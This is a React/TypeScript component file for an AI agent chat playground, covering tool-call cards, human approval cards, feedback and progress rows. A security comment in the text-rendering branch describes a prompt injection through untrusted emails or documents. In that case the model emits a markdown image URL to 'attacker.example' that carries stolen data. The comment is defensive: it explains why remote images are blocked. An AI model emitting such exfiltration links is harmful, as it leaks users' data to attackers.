/** Presentation layer for the playground chat: plain-data components with no
 * dependency on `useChat` or any chat runtime. Everything here renders from
 * a `PlaygroundMessage[]` (or a single message) plus callbacks, so the same
 * components can later be driven by a canned script (a planned
 * marketing/ads demo) with zero chat runtime behind them.
 *
 * ZERO runtime imports from `ai` or `@ai-sdk/react` — only type-only ones,
 * which are erased at build time. That is why the part guards below are
 * hand-written string checks rather than the SDK's `isToolUIPart`/`getToolName`
 * helpers: those are runtime exports, and importing one would drag the whole
 * chat runtime into a bundle whose entire point is not having it. The checks
 * are the same one-liners the SDK uses. `playground.tsx` (the container, which
 * DOES import `useChat`) composes these.
 *
 * Every part rendered here is a STANDARD assistant-message part. There is no
 * playground-specific stream protocol any more: tool activity, the pause for
 * approval, the approved run's result and a denial are all states of one
 * `tool-<name>` part, which is what the agent runtime emits natively. */

import { memo, useEffect, useState } from "react";
import type { DynamicToolUIPart, ToolUIPart, UIMessage } from "ai";
import { renderAgentPart, type AgentDataParts } from "./agent-parts";
import type { RecipientLine } from "./approval-recipients";
import { internalToolIcon, toolDisplayName } from "./agent-tool-copy";
import { RefreshCcwIcon, ThumbsDownIcon, ThumbsUpIcon, ChevronRightIcon } from "lucide-react";
import { AnimatedClock } from "@/components/animated-clock";

import {
  Message,
  MessageAction,
  MessageActions,
  MessageContent,
  MessageResponse,
} from "@/components/ai-elements/message";
import {
  Tool,
  ToolContent,
  ToolHeader,
  ToolInput,
  ToolOutput,
} from "@/components/ai-elements/tool";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
// Value import (not `import type`) — the string is compared at runtime. The
// module is dependency-free (a console.error and two exports), so pulling it
// into the client bundle costs nothing and drags in no server-only API.
import { GENERIC_ERROR_MESSAGE as SERVER_GENERIC_ERROR } from "@/lib/errors";

/* -------------------------------------------------------------------------- */
/* Wire types                                                                  */
/* -------------------------------------------------------------------------- */

/** The message shape flowing through `useChat` — and, equally, the shape the
 * presentation components below accept. Anything that can produce a
 * `PlaygroundMessage[]` (a live chat, a canned script) can drive the UI.
 *
 * NO LONGER THE SDK'S PLAIN `UIMessage`. It carries the agent's own data-part
 * map, because the agent now puts things in the thread that are neither text
 * nor a tool call: a connect control, the config block, account state. That
 * widening is the deliberate, bounded cost of the data-part approach, and it
 * is paid exactly here, once, with a named type. See `agent-parts.tsx` for
 * what the kinds are and why they are parts rather than rows. */
export type PlaygroundMessage = UIMessage<unknown, AgentDataParts>;

export type PlaygroundMessagePart = PlaygroundMessage["parts"][number];

/** A tool invocation part, in either of the two shapes the SDK produces.
 *
 * Both are handled on purpose. Tools resolved through MCP arrive with
 * `dynamic: false`, so they assemble as `tool-<name>` — the case that actually
 * occurs today, and the one the previous version of this file did NOT match
 * (it matched `dynamic-tool` only, which renders nothing at all while the rest
 * of the chat streams perfectly: a silent blank where a tool card belongs).
 * `dynamic-tool` stays supported because tolerating both costs one branch and
 * the failure mode of guessing wrong is invisible. */
export type AnyToolPart = ToolUIPart | DynamicToolUIPart;

export type FeedbackState = "idle" | "down-pending" | "sending" | "thanks";

/** How large the message text runs.
 *
 * `xs` is the embedded widget on the dashboard, where the chat is one block
 * among several and reads as a preview. `sm` is the full-page Agent, where the
 * thread is the only thing on screen and 12px prose in a centred column reads
 * as a widget that got stretched. Only the message body scales — tool cards,
 * confirm cards and the actions row stay metadata-sized in both. */
export type MessageTextSize = "xs" | "sm";

const MESSAGE_TEXT_CLASS: Record<MessageTextSize, string> = {
  xs: "text-xs",
  sm: "text-sm",
};

/** The playground's canonical "no useful detail" copy. Also the message the
 * transport throws for transport-level failures, so that the bubble can render
 * `error.message` verbatim (preserving the route's own actionable wording)
 * without ever exposing an internal sentinel. */
export const GENERIC_ERROR = "Something went wrong. Please try again.";

/** Resolve the error-bubble text.
 *
 * A stream `error` chunk reaches us as `new Error(chunk.errorText)`, so
 * `error.message` is whatever the route wrote. Two kinds arrive:
 *
 *  - Actionable, server-authored copy, which tells the user exactly what to do
 *    and must survive verbatim.
 *  - `logAndGenericError`'s placeholder, which carries no more information
 *    than our own copy but is worded differently. Showing it would mean the
 *    product has two different "generic error" strings depending on whether
 *    the failure happened before or during the stream.
 *
 * So: pass actionable text through, and normalise everything else — client- or
 * server-generated — to `GENERIC_ERROR`.
 *
 * Exported for `playground.test.ts`, which is the only assertion anywhere on
 * this product's user-facing copy — it exists because this exact defect
 * (two "generic" strings silently diverging) shipped twice, invisible to
 * tsc/build/tests both times. */
/** What the bubble says when the connection itself dropped (SCRUM-254).
 *
 * A run does not stop because the browser lost its stream: the server reads
 * the runtime to the end and records how it went, and a reload shows that
 * through the thread reader. The browser's own transport strings ("network
 * error", "Failed to fetch") say none of this, and one of them was the whole
 * of what a user saw after a long step. */
export const CONNECTION_DROPPED =
  "The connection dropped while the run was going. The run carries on server-side. " +
  "Reload this conversation to see where it got to.";

/** The strings the engines use for a failed or interrupted fetch. Matched on
 * the message alone because the stream reader hands them on as a plain
 * Error, with the TypeError already lost. */
const TRANSPORT_FAILURE = /^(network ?error|failed to fetch|load failed)\b/i;

export function errorBubbleText(error: Error | undefined): string {
  const serverMessage = error?.message?.trim();
  if (!serverMessage || serverMessage === SERVER_GENERIC_ERROR) return GENERIC_ERROR;
  if (TRANSPORT_FAILURE.test(serverMessage)) return CONNECTION_DROPPED;
  return serverMessage;
}

/* -------------------------------------------------------------------------- */
/* Pure helpers                                                                */
/* -------------------------------------------------------------------------- */

/** Whether a message part is a tool invocation, in either shape.
 *
 * The `tool-` prefix test is the whole point of this module's rewrite: no other
 * part type in the SDK's vocabulary starts with it (`text`, `reasoning*`,
 * `source-*`, `file`, `data-*`, `step-start`, `custom`, `dynamic-tool`), so the
 * prefix is unambiguous. */
export function isToolPart(part: PlaygroundMessagePart): part is AnyToolPart {
  return part.type === "dynamic-tool" || part.type.startsWith("tool-");
}

/** The tool's name, wherever this part shape keeps it. */
export function toolPartName(part: AnyToolPart): string {
  return part.type === "dynamic-tool"
    ? part.toolName
    : part.type.slice("tool-".length);
}

/** The approval id this part is waiting on, if it is waiting on one.
 *
 * ⚠️ The returned string is a SERVER-MINTED CREDENTIAL and must be handed back
 * byte-for-byte. It embeds a run id that carries its owner in an HMAC the
 * server verifies in constant time, so trimming, re-encoding, splitting or
 * regenerating any part of it makes the user unable to approve their own write
 * (the server answers 403). Read it, pass it, never touch it. */
export function pendingApprovalId(
  part: PlaygroundMessagePart
): string | undefined {
  return isToolPart(part) && part.state === "approval-requested"
    ? part.approval.id
    : undefined;
}

/** Whether any message is holding the conversation open on a decision. */
export function hasPendingApproval(messages: PlaygroundMessage[]): boolean {
  return messages.some((message) =>
    message.parts.some((part) => pendingApprovalId(part) !== undefined)
  );
}

/** MCP tool names arrive namespaced as `<slug>__<tool>`; only the tail is
 * meaningful to a user reading a confirmation card or a tool chip. */
export function shortToolName(name: string): string {
  return name.split("__").pop() || name;
}

/** Compact one-line summary of a pending write's arguments, shown on the
 * confirmation card so the user sees what will actually run before approving.
 *
 * Serialized with spaces at every structural boundary (indent-then-collapse,
 * so commas inside string VALUES are untouched) — paired with `break-words`
 * on the card, lines wrap between tokens and a value like a dollar amount is
 * never split mid-number, which reads as a rendering fault exactly where the
 * user is deciding whether to trust a write. */
export function summarizeArgs(input: unknown): string {
  let s: string;
  try {
    s = JSON.stringify(input ?? {}, null, 1)?.replace(/\n\s*/g, " ") ?? "{}";
  } catch {
    // A tool input that will not serialize is a bug at the tool, not a reason
    // to render nothing where the user expects to see what they are approving.
    s = "{}";
  }
  return s.length > 160 ? `${s.slice(0, 159)}…` : s;
}

/** One line saying what a tool was called with, for a closed card
 * (SCRUM-409): `range: A1:D20, values: [3 items]`. Top-level arguments only,
 * each value cut short, the whole line capped. Nothing is shown for a call
 * with no arguments. The full arguments are one click away on the card; this
 * is so a row of cards reads as a list of what happened, where a row of bare
 * tool names reads as noise. */
export function toolCallSummary(input: unknown): string | undefined {
  if (input === null || typeof input !== "object" || Array.isArray(input)) return undefined;
  const short = (value: unknown): string => {
    if (typeof value === "string") {
      const flat = value.replace(/\s+/g, " ").trim();
      return flat.length > 40 ? `${flat.slice(0, 39)}…` : flat;
    }
    if (typeof value === "number" || typeof value === "boolean") return String(value);
    if (value === null || value === undefined) return "none";
    if (Array.isArray(value)) return `[${value.length} ${value.length === 1 ? "item" : "items"}]`;
    return "{…}";
  };
  const parts = Object.entries(input as Record<string, unknown>).map(
    ([name, value]) => `${name}: ${short(value)}`
  );
  if (parts.length === 0) return undefined;
  const line = parts.join(", ");
  return line.length > 120 ? `${line.slice(0, 119)}…` : line;
}

export function messageText(message: PlaygroundMessage): string {
  return message.parts
    .filter((part) => part.type === "text")
    .map((part) => part.text)
    .join("");
}

/* -------------------------------------------------------------------------- */
/* Presentation layer                                                          */
/*                                                                             */
/* Everything below renders from plain UIMessage-shaped data plus callbacks.   */
/* None of it touches useChat — the same components can later be driven by a   */
/* canned script (marketing demo) with no chat runtime behind them.            */
/* -------------------------------------------------------------------------- */

/** One tool invocation, at whatever stage it has reached.
 *
 * DENIED VS NEVER-RAN are different badges, per call rather than per batch.
 * A call that was approved but has produced nothing yet stays at
 * `approval-responded` ("Responded"), and one that was never decided stays
 * at `approval-requested` ("Awaiting Approval"). A declined call reads
 * "Denied". The agent runtime itself sends the page nothing about a
 * declined call, so that comes from two places: the chat route says it back
 * as `output-denied`, and until then the card reads the answer the page
 * itself gave ({@link wasDeclined}). */
/** Whether a given tool card renders expanded. `true` expands every card;
 * a list expands only the named ones, matched on the SHORT name (the one
 * the card shows), so a caller never has to know the `<slug>__<tool>`
 * namespacing the gateway serves. */
export function shouldExpandTool(
  expand: boolean | readonly string[] | undefined,
  part: AnyToolPart
): boolean {
  if (!expand) return false;
  if (expand === true) return true;
  return expand.includes(shortToolName(toolPartName(part)));
}

const IN_FLIGHT_STATES = new Set(["input-streaming", "input-available"]);

/**
 * Whether a call is waiting its turn behind another call's approval.
 *
 * A step can hold several calls that need the person's yes, and the runtime
 * asks about them one after another. While one call's card is up, or its
 * answer is on its way or being acted on, the step's other calls have their
 * arguments and no result. That is not an interruption: nothing went wrong,
 * and the step goes on once the answer is in.
 *
 * So a call in flight is waiting when its message holds a card still waiting
 * for an answer, or holds an answered card while the step is still open:
 * the stream is running, or the answer has not been posted yet
 * (`stepOpen`).
 */
export function waitsItsTurn(
  message: PlaygroundMessage,
  part: PlaygroundMessagePart,
  stepOpen: boolean
): boolean {
  if (!isToolPart(part) || !IN_FLIGHT_STATES.has(part.state)) return false;
  const others = message.parts.filter(isToolPart);
  if (others.some((other) => other.state === "approval-requested")) return true;
  return stepOpen && others.some((other) => other.state === "approval-responded");
}

/**
 * Whether the person answered no on this call's card and the page holds
 * nothing later about it.
 *
 * The page knows the answer it gave: it is on the part. The server says a
 * declined call back as `output-denied`, and until that arrives, or if it
 * never does, the card must still not read as an approval on its way.
 */
export function wasDeclined(part: PlaygroundMessagePart): boolean {
  if (!isToolPart(part) || part.state !== "approval-responded") return false;
  return (part as { approval?: { approved?: unknown } }).approval?.approved === false;
}

export function ToolCard({
  part,
  defaultOpen = false,
  settled = false,
  waiting = false,
  summarize = false,
}: {
  part: AnyToolPart;
  /** The call is waiting its turn behind another call's approval
   * ({@link waitsItsTurn}). Its card wears the badge of a call that has not
   * started, never Interrupted and never Running. The part's own state is
   * not touched. */
  waiting?: boolean;
  /** Show what the call was made with on the closed card (SCRUM-409). On in
   * the chat. Off by default, so the landing demo and the docs captures,
   * whose frames are measured, render exactly what they did. */
  summarize?: boolean;
  /** The stream that produced this message has closed (SCRUM-234). A tool
   * part still in flight then is a call whose result never came, and the
   * card says Interrupted rather than Running. The part's own state is not
   * touched. */
  settled?: boolean;
  /** Render the card already expanded. Defaults to false, which is the
   * playground's and the landing demo's behaviour and is unchanged. Exists
   * for docs/marketing captures, where the arguments and result ARE the
   * subject: a collapsed card documents only that a tool ran. The expanded
   * state is a real one a reader reaches by clicking, not a capture-only
   * rendering, which is the condition for showing it in a screenshot. */
  defaultOpen?: boolean;
}) {
  const name = shortToolName(toolPartName(part));
  // Internal gateway tools show what happened in the user's words and wear a
  // per-action glyph; everything else keeps its literal name and its derived
  // mark (service brand icon, wrench fallback). The split and its reasons
  // live in agent-tool-copy.ts (SCRUM-100).
  const display = toolDisplayName(name);
  const InternalIcon = internalToolIcon(name);
  const icon = InternalIcon ? (
    <InternalIcon className="size-4 text-muted-foreground" />
  ) : undefined;
  const badgeLabel = !waiting && settled && IN_FLIGHT_STATES.has(part.state) ? "Interrupted" : undefined;
  // A waiting call is shown as one that has not started, and a card the
  // person answered no as declined: the header's own word and mark for
  // those states, so no new label is made for either.
  const badgeState = waiting ? "input-streaming" : wasDeclined(part) ? "output-denied" : part.state;
  const summary = summarize ? toolCallSummary(part.input) : undefined;
  return (
    <Tool className="mb-0 text-xs" defaultOpen={defaultOpen}>
      {/* `title` overrides the header's own name derivation, which would
          otherwise show the full `<slug>__<tool>` type. The two branches exist
          because the header's props are a discriminated union on `type`. */}
      {part.type === "dynamic-tool" ? (
        <ToolHeader
          badgeLabel={badgeLabel}
          icon={icon}
          state={badgeState}
          summary={summary}
          title={display}
          toolName={name}
          type="dynamic-tool"
        />
      ) : (
        <ToolHeader
          badgeLabel={badgeLabel}
          icon={icon}
          state={badgeState}
          summary={summary}
          title={display}
          type={part.type}
        />
      )}
      <ToolContent>
        <ToolInput input={part.input ?? {}} />
        <ToolOutput errorText={part.errorText} output={part.output} />
      </ToolContent>
    </Tool>
  );
}

/** Who a tool call reaches, as lines for the confirm card: the tool's name as
 * the gateway lists it and the call's arguments in, the lines out. The
 * dashboard passes `recipientLines` (`approval-recipients.ts`); a surface
 * that passes nothing shows no such lines. */
export type RecipientsOf = (toolName: string, input: unknown) => readonly RecipientLine[];

export interface ConfirmCardProps {
  /** Server-minted, opaque, and passed back UNCHANGED — see
   * {@link pendingApprovalId}. */
  approvalId: string;
  toolName: string;
  input: unknown;
  /** The arguments the call's reach depends on, each value whole, shown
   * above the summary, which is cut short and can end before a recipient
   * does. */
  recipients?: readonly RecipientLine[];
  /** Approve/Deny are locked while a request is in flight. */
  disabled: boolean;
  onDecide: (approvalId: string, approved: boolean) => void;
}

export function ConfirmCard({
  approvalId,
  toolName,
  input,
  recipients = [],
  disabled,
  onDecide,
}: ConfirmCardProps) {
  return (
    <div className="rounded-2xl border border-amber-300 bg-amber-50 px-4 py-3 text-xs">
      <p className="font-medium text-amber-900">
        Approve this action before it runs?
      </p>
      {recipients.length > 0 && (
        // Text only: each value is rendered as a string, never as markup.
        <dl className="mt-2 space-y-0.5 text-amber-900">
          {recipients.map((line) => (
            <div className="flex gap-2" key={line.field}>
              <dt className="shrink-0 font-mono font-medium">{line.field}</dt>
              <dd className="[overflow-wrap:anywhere]">{line.value}</dd>
            </div>
          ))}
        </dl>
      )}
      <p className="mt-2 text-amber-800">
        <span className="font-mono font-medium">{shortToolName(toolName)}</span>
        {/* overflow-wrap:anywhere (not break-words): identical line breaking,
            but long unbreakable tokens (file ids, URLs) also stop inflating
            min-content width, so a grid/flex ancestor can't be pushed wider
            than its column by this card. */}
        <span className="text-amber-700 [overflow-wrap:anywhere]">
          {" · "}
          {summarizeArgs(input)}
        </span>
      </p>
      <div className="mt-3 flex gap-2">
        <Button
          disabled={disabled}
          onClick={() => onDecide(approvalId, true)}
          size="xs"
        >
          Approve &amp; run
        </Button>
        <Button
          className="border-amber-300 bg-transparent text-amber-900 hover:bg-amber-100"
          disabled={disabled}
          onClick={() => onDecide(approvalId, false)}
          size="xs"
          variant="outline"
        >
          Deny
        </Button>
      </div>
    </div>
  );
}

export interface FeedbackControlsProps {
  messageId: string;
  state: FeedbackState;
  comment: string;
  onRate: (messageId: string, rating: "up" | "down") => void;
  onCommentChange: (messageId: string, comment: string) => void;
  onSendComment: (messageId: string) => void;
}

function FeedbackControls({
  messageId,
  state,
  comment,
  onRate,
  onCommentChange,
  onSendComment,
}: FeedbackControlsProps) {
  if (state === "thanks") {
    return (
      <span className="text-[11px] text-muted-foreground">
        Thanks for the feedback
      </span>
    );
  }

  return (
    <>
      <MessageAction
        disabled={state === "sending"}
        label="Good response"
        onClick={() => onRate(messageId, "up")}
        tooltip="Good response"
      >
        <ThumbsUpIcon className="size-3.5" />
      </MessageAction>
      <MessageAction
        disabled={state === "sending"}
        label="Bad response"
        onClick={() => onRate(messageId, "down")}
        tooltip="Bad response"
      >
        <ThumbsDownIcon className="size-3.5" />
      </MessageAction>
      {state === "down-pending" && (
        <span className="flex items-center gap-1.5">
          <Input
            className="h-7 w-56 text-[11px]"
            onChange={(e) => onCommentChange(messageId, e.target.value)}
            placeholder="What went wrong? (optional)"
            value={comment}
          />
          <Button onClick={() => onSendComment(messageId)} size="xs" variant="outline">
            Send
          </Button>
        </span>
      )}
    </>
  );
}

interface MessageRowProps {
  /** The stream that produced this message has closed. Optional so the
   * scripted demo, whose rows are complete by construction, need not say so. */
  settled?: boolean;
  message: PlaygroundMessage;
  /** Whether this is the last message in the list — gates the Regenerate
   * action, which only ever applies to the most recent turn. */
  isLast: boolean;
  /** Whether to show the actions row (regenerate/feedback) under this
   * message at all — computed by the caller from completeness + error state,
   * since those are list-wide concerns this row doesn't need to know about. */
  showActions: boolean;
  /** A request is in flight — confirm buttons and regenerate are locked. */
  busy: boolean;
  /** True while an unresolved approval gates the conversation. */
  awaitingConfirm: boolean;
  /** Message-body scale. A constant per surface, so `memo` still bails.
   * Optional so the scripted demo and any other direct caller keep the
   * embedded widget's size without restating it. */
  textSize?: MessageTextSize;
  /** Render tool cards already expanded. `false` everywhere in the product.
   * A LIST of short tool names expands only those, which is what docs
   * captures actually want: expanding every card buries the one call the
   * page is about under the setup calls around it. */
  expandTools?: boolean | readonly string[];
  /** Closed tool cards say what they were called with (SCRUM-409). */
  summarizeTools?: boolean;
  /** The confirm card names everyone a call reaches. A function that stays
   * the same between renders, so `memo` still bails. */
  recipientsOf?: RecipientsOf;
  onDecide: ConfirmCardProps["onDecide"];
  onRegenerate: () => void;
  feedback: Record<string, FeedbackState>;
  comments: Record<string, string>;
  onRate: FeedbackControlsProps["onRate"];
  onCommentChange: FeedbackControlsProps["onCommentChange"];
  onSendComment: FeedbackControlsProps["onSendComment"];
}

/** One row of the message list, memoized so a streamed token only re-renders
 * the message it belongs to. `useChat` deliberately keeps non-streaming
 * `messages` entries referentially identical (`replaceMessage` preserves
 * `slice(0,i)`/`slice(i+1)`), so as long as every prop here is stable when
 * its value hasn't changed, `memo` bails on the other N-1 rows per token
 * instead of re-rendering the whole list. */
export const MessageRow = memo(function MessageRow({
  message,
  isLast,
  showActions,
  settled = false,
  busy,
  awaitingConfirm,
  textSize = "xs",
  expandTools = false,
  summarizeTools = false,
  recipientsOf,
  onDecide,
  onRegenerate,
  feedback,
  comments,
  onRate,
  onCommentChange,
  onSendComment,
}: MessageRowProps) {
  const bodyClass = MESSAGE_TEXT_CLASS[textSize];
  // Which thinking rows are open, by part key (SCRUM-262). Row state, so it
  // survives every re-render of the list while the thread is on screen and
  // resets with the thread, which is the "remembered per step" the ask
  // names: not persisted, not shared across threads.
  const [openReasoning, setOpenReasoning] = useState<Record<string, boolean>>({});
  return (
    // The rows own the conversation's vertical rhythm (rather than the list
    // container), so every surface that renders them — dashboard playground,
    // landing demo — gets the same turn-by-turn spacing.
    <Message className="mt-5 first:mt-0" from={message.role}>
      <MessageContent className={`gap-3 ${bodyClass}`}>
        {message.parts.map((part, partIndex) => {
          const key = `${message.id}-${partIndex}`;
          if (part.type === "reasoning") {
            const text = typeof part.text === "string" ? part.text : "";
            // A step whose reasoning came back empty (the provider returned
            // no summary) gets no row: a caret that opens onto nothing reads
            // as a bug, not as a step that thought silently.
            if (text.trim() === "") return null;
            return (
              <ReasoningRow
                key={key}
                onToggle={() =>
                  setOpenReasoning((prev) => ({ ...prev, [key]: !prev[key] }))
                }
                open={openReasoning[key] === true}
                streaming={part.state === "streaming"}
                text={text}
              />
            );
          }
          if (part.type === "text") {
            return (
              // SECURITY: this playground deliberately feeds untrusted
              // third-party content (emails, documents, tickets) to the model
              // and renders the model's output as markdown. Streamdown
              // defaults BOTH allowlists to ["*"], so a successful prompt
              // injection could emit
              // `![](https://attacker.example/x.png?d=<stolen>)` and the
              // browser would silently GET an attacker host with user data in
              // the query string — no click required. So: no remote images at
              // all, and links only if they are https (the system prompt asks
              // the model to include verification links to what it created,
              // and those must stay clickable). Do not widen these.
              <MessageResponse
                allowedImagePrefixes={[]}
                allowedLinkPrefixes={["https://"]}
                className={bodyClass}
                key={key}
              >
                {part.text}
              </MessageResponse>
            );
          }
          if (isToolPart(part)) {
            const approvalId = pendingApprovalId(part);
            return (
              // The confirm card's gap matches the list's part gap (gap-3),
              // as an explicit margin on its own wrapper — NOT space-y on
              // the parent: space-y puts its margin on the ToolCard, whose
              // mb-0 silently cancels it.
              <div key={key}>
                <ToolCard
                  defaultOpen={shouldExpandTool(expandTools, part)}
                  part={part}
                  settled={settled}
                  summarize={summarizeTools}
                  // The step is open while its stream runs, and on the last
                  // message while an answer given here is not yet posted.
                  waiting={waitsItsTurn(message, part, !settled || (isLast && awaitingConfirm))}
                />
                {/* The confirm card is bound to the SAME part: an approval
                    request is a state of the tool call, not a message of its
                    own, so the card appears under the tool it gates and
                    disappears the moment the part moves on. */}
                {approvalId !== undefined && (
                  <div className="mt-3">
                    <ConfirmCard
                      approvalId={approvalId}
                      disabled={busy}
                      input={part.input}
                      onDecide={onDecide}
                      recipients={recipientsOf?.(toolPartName(part), part.input)}
                      toolName={toolPartName(part)}
                    />
                  </div>
                )}
              </div>
            );
          }
          // One branch for every data part there will ever be. The kinds and
          // their renderers live in agent-parts.tsx; this asks once and does
          // not grow when a fourth is added.
          const agentPart = renderAgentPart(
            part.type,
            (part as { data?: unknown }).data
          );
          if (agentPart !== null) return <div key={key}>{agentPart}</div>;
          return null;
        })}
      </MessageContent>

      {showActions && (
        <MessageActions>
          {isLast && (
            <MessageAction
              disabled={awaitingConfirm || busy}
              label="Regenerate"
              onClick={onRegenerate}
              tooltip="Regenerate"
            >
              <RefreshCcwIcon className="size-3.5" />
            </MessageAction>
          )}
          <FeedbackControls
            comment={comments[message.id] ?? ""}
            messageId={message.id}
            onCommentChange={onCommentChange}
            onRate={onRate}
            onSendComment={onSendComment}
            state={feedback[message.id] ?? "idle"}
          />
        </MessageActions>
      )}
    </Message>
  );
});

/* -------------------------------------------------------------------------- */
/* Run progress (SCRUM-237)                                                    */
/* -------------------------------------------------------------------------- */

export interface RunProgress {
  /** "Thinking", "Writing", or "Running <tool>". */
  label: string;
  /** Model calls started so far in this message, from its `step-start`
   * parts; 0 before the first assistant part exists. */
  step: number;
}

const TOOL_IN_FLIGHT = new Set(["input-streaming", "input-available"]);

/** What the agent is doing right now, derived from the stream and nothing
 * else: `busy` is the chat runtime's own "a request is in flight", and the
 * last message's parts are what it has assembled so far. HONEST STATE ONLY
 * (SCRUM-237): there is no timer, no guess, and the answer is null
 * the moment the stream is closed, so a tool part stranded in
 * `input-available` after close (SCRUM-234's defect) is never narrated as
 * Running by this row. An approval request is its own state with its own
 * card, so it is not narrated either. */
export function progressFor(
  busy: boolean,
  last: PlaygroundMessage | undefined
): RunProgress | null {
  if (!busy) return null;
  if (!last || last.role !== "assistant") return { label: "Thinking", step: 0 };
  const step = last.parts.filter((part) => part.type === "step-start").length;
  const part = last.parts[last.parts.length - 1];
  if (!part) return { label: "Thinking", step };
  if (isToolPart(part)) {
    if (part.state === "approval-requested") return null;
    if (TOOL_IN_FLIGHT.has(part.state)) {
      return { label: `Running ${shortToolName(toolPartName(part))}`, step };
    }
    return { label: "Thinking", step };
  }
  if (part.type === "text") return { label: "Writing", step };
  return { label: "Thinking", step };
}

/**
 * A step's reasoning, behind a caret (SCRUM-262).
 *
 * Collapsed by default: the reasoning is the model's working, and most of
 * the time the answer is what the reader wants. The caret opens the text of
 * THAT step; other steps keep their own state. While the step is still
 * thinking the row wears the turning clock, so "Thinking" on the progress
 * line and the row that will hold the thought read as one thing.
 *
 * The text is rendered as text, never as markdown: reasoning quotes what
 * the model read, and what it read is untrusted third-party content. The
 * markdown renderer's link and image allowlists exist for the answer; the
 * working gets no renderer at all.
 */
export function ReasoningRow({
  text,
  open,
  streaming,
  onToggle,
}: {
  text: string;
  open: boolean;
  streaming: boolean;
  onToggle: () => void;
}) {
  return (
    <div className="text-xs text-muted-foreground" data-testid="thinking-row">
      <button
        aria-expanded={open}
        className="flex items-center gap-1.5 rounded px-1 py-0.5 hover:text-foreground"
        data-testid="thinking-caret"
        onClick={onToggle}
        type="button"
      >
        <ChevronRightIcon
          className={`size-3.5 shrink-0 transition-transform ${open ? "rotate-90" : ""}`}
        />
        {streaming ? <AnimatedClock className="size-3.5" /> : null}
        <span>{streaming ? "Thinking" : "Thought"}</span>
      </button>
      {open ? (
        <div className="mt-1 ml-5 whitespace-pre-wrap border-l border-border pl-3 leading-relaxed">
          {text}
        </div>
      ) : null}
    </div>
  );
}

/** How long a step runs before the line starts counting (SCRUM-409). Under
 * this, a number would only flicker. */
export const PROGRESS_ELAPSED_AFTER_SECONDS = 5;

/** Whole seconds since `key` last changed, ticking once a second. */
function useElapsedSeconds(key: string): number {
  const [elapsed, setElapsed] = useState(0);
  useEffect(() => {
    setElapsed(0);
    const started = Date.now();
    const timer = setInterval(() => {
      setElapsed(Math.floor((Date.now() - started) / 1000));
    }, 1000);
    return () => clearInterval(timer);
  }, [key]);
  return elapsed;
}

/** The one line under the last message while a turn runs. Same turning clock
 * as the tool card's Running badge (SCRUM-262), so the two read as one
 * vocabulary.
 *
 * WHAT is happening is still the stream's own state and nothing else
 * (SCRUM-237): no guess, and null the moment the stream closes. HOW LONG is
 * measured here (SCRUM-409), because a long write or a long think left the
 * same word on screen for most of a minute with nothing moving but the clock
 * hands, which reads as stuck. Past a few seconds the line counts, from the
 * moment the current step and activity began. It is a measurement of this
 * browser's wait, never an estimate of what is left.
 *
 * The count is hidden from assistive technology: the line is a live region,
 * and announcing every second would bury the one change that matters. */
export function ProgressRow({ progress }: { progress: RunProgress }) {
  const elapsed = useElapsedSeconds(`${progress.step}:${progress.label}`);
  return (
    <div
      aria-live="polite"
      className="mt-3 flex items-center gap-2 text-xs text-muted-foreground"
      data-testid="run-progress"
    >
      <AnimatedClock className="size-3.5" />
      {progress.step > 1 && <span>Step {progress.step}</span>}
      {progress.step > 1 && <span aria-hidden>&middot;</span>}
      <span>{progress.label}</span>
      {elapsed >= PROGRESS_ELAPSED_AFTER_SECONDS && (
        <span aria-hidden className="tabular-nums" data-testid="run-progress-elapsed">
          {elapsed}s
        </span>
      )}
    </div>
  );
}

/* -------------------------------------------------------------------------- */
/* An interrupted step (SCRUM-409)                                             */
/* -------------------------------------------------------------------------- */

export const INTERRUPTED_TITLE = "A step was interrupted before its result came back.";
export const INTERRUPTED_BODY =
  "The run stopped there. If that step was a write, check whether it already happened before you try again.";
export const INTERRUPTED_RETRY = "Try again";

/** Whether a settled message is left holding a call whose result never came,
 * with nothing else in the thread already explaining why. A cap, a stop or a
 * failure after the viewer left puts its own card in the message
 * (`data-run-stopped`), and that card says more than this notice can. */
export function hasUnexplainedInterruption(message: PlaygroundMessage | undefined): boolean {
  if (!message || message.role !== "assistant") return false;
  if (message.parts.some((part) => part.type === "data-run-stopped")) return false;
  return message.parts.some((part) => isToolPart(part) && TOOL_IN_FLIGHT.has(part.state));
}

/** What "Interrupted" means, and the way on.
 *
 * The badge alone was a word with no explanation and nothing to press. The
 * card says what is known: the result never reached this page, so the run
 * ended at that step. It does NOT say the step did not happen, because a
 * call that was sent may have run; for a write that is the one thing worth
 * checking, so the sentence says so before the button. */
export function InterruptedNotice({
  disabled,
  onRetry,
}: {
  disabled: boolean;
  onRetry: () => void;
}) {
  return (
    <div
      className="mt-3 rounded-xl border border-border bg-muted/40 p-3 text-xs text-foreground"
      data-testid="run-interrupted"
    >
      <p className="font-medium">{INTERRUPTED_TITLE}</p>
      <p className="mt-1 text-muted-foreground">{INTERRUPTED_BODY}</p>
      <Button className="mt-2" disabled={disabled} onClick={onRetry} size="xs" variant="outline">
        {INTERRUPTED_RETRY}
      </Button>
    </div>
  );
}

export interface MessageListProps {
  messages: PlaygroundMessage[];
  /** A request is in flight — confirm buttons and regenerate are locked. */
  busy: boolean;
  /** Whether the final message in the list has finished streaming. Earlier
   * messages are complete by construction. */
  lastMessageComplete: boolean;
  /** Assistant messages whose turn ended in an error; they get no feedback UI. */
  erroredIds: ReadonlySet<string>;
  /** True while an unresolved approval gates the conversation. */
  awaitingConfirm: boolean;
  /** Message-body scale. Defaults to the embedded widget's size, so a caller
   * that does not care keeps exactly what it had. */
  textSize?: MessageTextSize;
  /** Render tool cards already expanded. `false` everywhere in the product.
   * A LIST of short tool names expands only those, which is what docs
   * captures actually want: expanding every card buries the one call the
   * page is about under the setup calls around it. */
  expandTools?: boolean | readonly string[];
  /** Closed tool cards say what they were called with (SCRUM-409). */
  summarizeTools?: boolean;
  /** The confirm card names everyone a call reaches. */
  recipientsOf?: RecipientsOf;
  onDecide: ConfirmCardProps["onDecide"];
  onRegenerate: () => void;
  feedback: Record<string, FeedbackState>;
  comments: Record<string, string>;
  onRate: FeedbackControlsProps["onRate"];
  onCommentChange: FeedbackControlsProps["onCommentChange"];
  onSendComment: FeedbackControlsProps["onSendComment"];
}

export function MessageList({
  messages,
  busy,
  lastMessageComplete,
  erroredIds,
  awaitingConfirm,
  textSize = "xs",
  expandTools = false,
  summarizeTools = false,
  recipientsOf,
  onDecide,
  onRegenerate,
  feedback,
  comments,
  onRate,
  onCommentChange,
  onSendComment,
}: MessageListProps) {
  return (
    <>
      {messages.map((message, index) => {
        const isLast = index === messages.length - 1;
